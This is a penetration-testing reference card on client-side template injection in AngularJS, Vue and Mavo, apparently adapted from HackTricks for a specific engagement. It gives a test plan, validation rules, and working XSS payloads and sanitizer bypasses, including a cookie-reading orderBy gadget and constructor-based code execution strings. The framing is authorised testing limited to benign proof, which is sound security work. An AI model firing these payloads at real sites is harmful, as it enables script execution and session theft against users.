# Client-Side Template Injection (CSTI)

`pentesting-web/client-side-template-injection-csti.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/client-side-template-injection-csti.md)

> User input compiled/evaluated as client-side template syntax (AngularJS/Vue/Mavo/Alpine) executes arbitrary JavaScript in the victim's browser, even against sandboxed or sanitized frameworks via version-specific gadgets and parser differentials.

## Fire when you see (fingerprints)
- AngularJS: ng-app, ng-controller, ng-bind, ng-bind-html, window.angular
- Vue: v-* directives, Vue-controlled DOM roots, Vue globals/devtools markers
- Alpine.js: x-data, x-html, x-on attributes
- Mavo: mv-* / data-mv-* attributes
- Reflection lands inside a framework-processed DOM region (not inert text)
- Rich-text editor / Markdown preview that sanitizes then framework-mounts


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* reflection lands inside a framework-processed DOM region (Vue-controlled root / `v-` directive / Nuxt mount), not an inert text node. *do:* inject a unique marker, confirm where it lands. *expect:* marker inside a framework-controlled subtree · *→* pass: P1 · fail: inert HTML sink → this is plain HTML-injection/XSS, use the xss card, stop.
- [P0.2] **Build check (decisive here):** fingerprint says www Vue is COMPILED (not dev) → likely runtime-only, which does NOT compile client template strings. *do:* look for a full build / `Vue.compile` / dynamic `template:` compilation / `v-html`. *expect:* branch — compiler present → raw-mustache path live; runtime-only → only `v-html`/gadget + prototype-pollution-chain paths. Controlled victim profile; proxy on; baseline.

**P1 · Surface mapping**
- [P1.1] www (Vue): params/fields reflected into Vue roots; `v-html` bindings; rich-text editor / markdown preview that sanitizes then mounts.
- [P1.2] news (Nuxt): SSR + hydration reflections; distinct bundle & token (`ssid`).
- [P1.3] Sanitizer-ordering surfaces: `igSanitizeHtml` (escapes `&<>` but **not quotes** → quote-based directive injection survives) feeding a Vue-mounted region; any escape-then-DOMPurify-then-mount flow.
- [P1.4] Legacy pockets: grep for AngularJS/Alpine/Mavo markers (`ng-app`/`ng-controller`, `x-data`, `mv-`/`data-mv-`) in embedded/legacy widgets — enumerate; fire framework-specific payloads only if present.

**P2 · Detection probes**
- [P2.1] *do:* probe `{{7*7}}` / `{{1+1}}` in a Vue-controlled reflection. *expect:* renders `49`/`2` = template compiled (susceptible); literal braces = not compiled · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* (runtime-only branch) target `v-html` / an existing directive with quote-based payloads (igSanitizeHtml leaves quotes intact). *expect:* attribute/directive context breaks out · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* parser-differential — `<xyzabcd>\n{{7*7}}` (invalid tag before the expression); compare raw response vs sanitized DOM vs post-mount DOM. *expect:* live DOM renders `49` after the sanitizer strips the invalid tag = exploitable boundary · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* baseline (marker only, no template syntax) vs one-changed-variable (add the evaluated expression). *expect:* arithmetic evaluates only in the modified request, in the **live DOM** (not just the response source) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* Vue 3 `{{_openBlock.constructor('alert(1)')()}}` — if `_openBlock` absent, enumerate nearby helpers (`_createBlock`/`_toDisplayString`/`_createVNode`/`_Vue.h`, see Payloads); Vue 2 `{{constructor.constructor('alert(1)')()}}`. *expect:* benign alert/callback in victim context. Floor: benign callback only, then stop.
- [P4.2] *do:* `v-html` gadget `"><div v-html="''.constructor.constructor('…')()">` when raw mustache won't compile. *expect:* JS exec via the gadget. Floor: benign only.
- [P4.3] *do:* legacy pocket if P1.4 found one — Angular `{{constructor.constructor('alert(1)')()}}` / `<input ng-focus=$event.view.alert('XSS')>` (≥1.6) or ng-csp `orderBy`+event-path (see Payloads); Mavo `[self.alert(1)]`/`<a data-mv-if='1 or self.alert(1)'>` to bypass JS-token filters. *expect:* exec in that widget's context.

**P5 · Escalation & chaining**
- [P5.1] CSTI → arbitrary JS in victim context; stop at the benign callback. Honest ceiling: reflected vs **stored** (a rich-text/markdown-stored expression that compiles for other users is the higher ceiling).
- [P5.2] Chain FROM prototype pollution (Related): confirmed PP source + full Vue build/`Vue.compile` → pollute `Object.prototype.staticClass`/`staticStyle` → trigger compile → JS exec (vue-template-compiler 2.x, no Vue2 patch). Pivot: compiler + PP source both confirmed; remove the polluted prop between tests. (Server-side analogue = SSTI→RCE, different card — not here.)

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: baseline (literal braces) vs evaluated (`49`) + the benign exec callback; for parser-differential, all three DOM states (raw / sanitized / post-mount); raw req/resp + screenshot/HAR. Run the 8-gate; severity = demonstrated ceiling — and note a runtime-only build may cap this at "no raw-template compile" (refuted unless a gadget or PP path lands).

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence to this card's `## Live results` and engagement memory (e.g. "www runtime-only Vue — `{{7*7}}` inert; refuted as standalone CSTI; `v-html` gadget path open"). Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** two gated stages in a controlled browser: (1) template compiles — `{{7*7}}` renders `49` (and `{{1+1}}`→`2`) in the LIVE DOM (post-mount), not merely in the response source; literal `{{7*7}}` = not compiled; then (2) a benign exec marker EXECUTES in victim context via the framework (sentinel `window.__x=1`/`console.log`), not that the payload appears in HTML. Runtime-only Vue where `{{…}}` stays inert = true negative for standalone CSTI (refute) unless a `v-html` gadget or a prototype-pollution→compile chain lands.
- **Success shapes:** per-engine — Vue 3 `{{_openBlock.constructor('…')()}}` (enumerate nearby helpers `_createBlock`/`_toDisplayString`/`_createVNode`/`_Vue.h`; name varies by build); Vue 2 `{{constructor.constructor('…')()}}`; Vue `v-html` gadget `''.constructor.constructor('…')()` when raw mustache won't compile; AngularJS ≥1.6 `{{constructor.constructor('…')()}}`/`ng-focus=$event.view…`, ng-csp `orderBy`+event-path; Mavo `[self.alert(1)]`/`data-mv-if` (non-JS syntax bypasses JS-token filters); parser-differential `<xyzabcd>\n{{7*7}}` where `igSanitizeHtml`/DOMPurify strips the invalid tag then exposes the expression to Vue (confirm across all three DOM states: raw / sanitized / post-mount).
- **Benign proof (floor):** DOM marker (`window.__x`/`console.log`) only, never `alert/confirm/prompt`; own profile; stop at JS-execution proof; remove any polluted prototype prop between tests on the PP-chain path.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — arbitrary JS in victim context; a STORED expression that compiles for other users (rich-text / markdown) is the higher ceiling; chain to ATO only if a session action actually lands.
- **Fallback:** clean deterministic oracle (live-DOM `49` + benign marker execution). Server-side SSTI→RCE is a different card.

**Dedup:** per-input · key = the reflection point (param/field + the framework-controlled region) × framework/build — each injectable sink is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm reflection with a unique marker, then probe {{7*7}} / {{1+1}} — rendered 49/2 = template evaluated, literal braces = not
- If {{...}} not evaluated, hunt directive/event sinks (ng-focus, v-html, inline bindings, alternate delimiters, dynamic compilation)
- Mavo probe [7*7]
- Parser-differential test: compare raw response vs sanitized DOM vs post-mount DOM; an invalid tag before the expression (<xyzabcd>{{7*7}}) can survive escaping then be exposed by DOMPurify to Vue
- Fingerprint framework & version FIRST (AngularJS <1.6 vs >=1.6, Vue runtime-only vs full-compiler build)


## Exploitation
- AngularJS >=1.6 (sandbox removed): {{constructor.constructor('alert(1)')()}} / {{$on.constructor('alert(1)')()}} / <input ng-focus=$event.view.alert('XSS')>
- AngularJS ng-csp/CSP mode: orderBy filter + event path — <input ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>
- Vue 2: {{constructor.constructor('alert(1)')()}} ; Vue 3: {{_openBlock.constructor('alert(1)')()}} and _createBlock/_toDisplayString/_createVNode/_Vue.h helper variants
- Vue v-html gadget: "><div v-html="''.constructor.constructor('…')()">
- Vue 2 compiler as prototype-pollution gadget: pollute Object.prototype.staticClass/staticStyle, then trigger template compilation → JS exec (vue-template-compiler 2.0.0–<3.0.0, no Vue2 patch)
- Mavo non-JS expression syntax: [(1,alert)(1)], [self.alert(1)], <a data-mv-if='1 or self.alert(1)'> — bypasses JS-token filters
- Wiki.js-style sanitizer-ordering: <xyzabcd>{{constructor.constructor('alert(1)')()}} after DOMPurify strips invalid tag


## Escalation
- CSTI → arbitrary JS in victim context (benign alert/callback proof, then stop)
- Vue 2 CSTI as second stage of client-side prototype-pollution chain (pollution source → full-build/Vue.compile present → trigger compile)
- SSTI (server) is the server-side analogue — escalate to RCE there, not here


## Bypasses
- AngularJS >=1.6 removed the expression sandbox — direct constructor payloads work
- ng-csp/CSP mode still exploitable via orderBy + event path
- Sanitizer ordering: escape-then-DOMPurify restructures markup and re-activates a previously neutralized mustache before framework compile
- Mavo expression parser accepts non-JavaScript syntax, evading filters that only match classic JS tokens like alert(1)


## Payloads
```
{{7*7}} / {{1+1}} (detection)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
<input ng-focus=$event.view.alert('XSS')>
<input ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>
{{_openBlock.constructor('alert(1)')()}} / {{_createBlock.constructor('alert(1)')()}} / {{_Vue.h.constructor`alert(1)`()}}
{{this.constructor.constructor('alert("foo")')()}} (Vue URL param)
[7*7] / [self.alert(1)] / <a data-mv-if='1 or self.alert(1)'>test</a> (Mavo)
<xyzabcd>\n{{7*7}} then {{constructor.constructor('alert(1)')()}} (parser differential)
```


## Tools
- ACSTIS / angularjs-csti-scanner (crawl, version-aware payloads, verification)
- Burp Web Security Academy CSTI labs & XSS cheat sheet
- Auto_Wordlists/ssti.txt


## Notes
- Not every HTML injection into a framework is CSTI — must confirm template is COMPILED/evaluated, not just inserted as inert HTML
- Runtime-only Vue builds do NOT compile client template strings; need full compiler build or Vue.compile
- Vue 3 exposed helper name varies by build — enumerate nearby helpers, don't assume _openBlock
- Remove polluted prototype property between tests to avoid breaking unrelated components


## Related
- pentesting-web/ssti-server-side-template-injection/
- pentesting-web/xss-cross-site-scripting/
- network-services-pentesting/pentesting-web/vuejs.md

